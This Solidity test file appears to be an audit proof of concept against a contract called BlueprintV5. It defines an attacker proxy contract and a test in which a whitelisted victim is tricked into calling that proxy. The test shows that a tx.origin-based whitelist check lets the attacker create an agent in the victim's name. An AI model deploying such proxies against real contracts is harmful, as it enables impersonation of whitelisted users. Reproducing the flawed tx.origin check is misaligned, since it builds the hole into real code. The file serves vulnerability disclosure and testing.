// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";
import "../../src/BlueprintV5.sol";

contract AttackerProxy_9008_L00_r2 {
    BlueprintV5 public blueprint;

    constructor(BlueprintV5 _blueprint) {
        blueprint = _blueprint;
    }

    function spoof(
        bytes32 _projectId,
        string memory _base64Proposal,
        address _worker,
        string memory _serverURL,
        uint256 _tokenId
    ) external returns (bytes32) {
        // msg.sender here is this contract (attacker), tx.origin is the victim EOA
        return blueprint.createAgentWithWhitelistUsers(
            _projectId, _base64Proposal, _worker, _serverURL, _tokenId
        );
    }
}

contract Exploit_9008_L00_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = vm.addr(0xB0B);

        // Owner whitelists only the victim.
        blueprint.addWhitelistAddress(victim);
        assertTrue(blueprint.isWhitelistUser(victim));

        // Set up NFT so the tokenId=0 branch would succeed if the gate were bypassed.
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, 0);

        // Attacker deploys the proxy.
        AttackerProxy_9008_L00_r2 proxy = new AttackerProxy_9008_L00_r2(blueprint);
        _attacker(address(proxy));

        // Victim (tx.origin) is tricked into calling the attacker's proxy.
        vm.prank(victim);
        bytes32 reqId = proxy.spoof(
            projectId,
            "base64Proposal",
            workerAddress,
            "https://server.example.com",
            0
        );

        // Agent was created even though the immediate caller (proxy) was never whitelisted.
        assertTrue(reqId != bytes32(0), "agent not created");
        assertEq(blueprint.getLatestDeploymentRequestID(victim), reqId, "request id mismatch");
    }
}

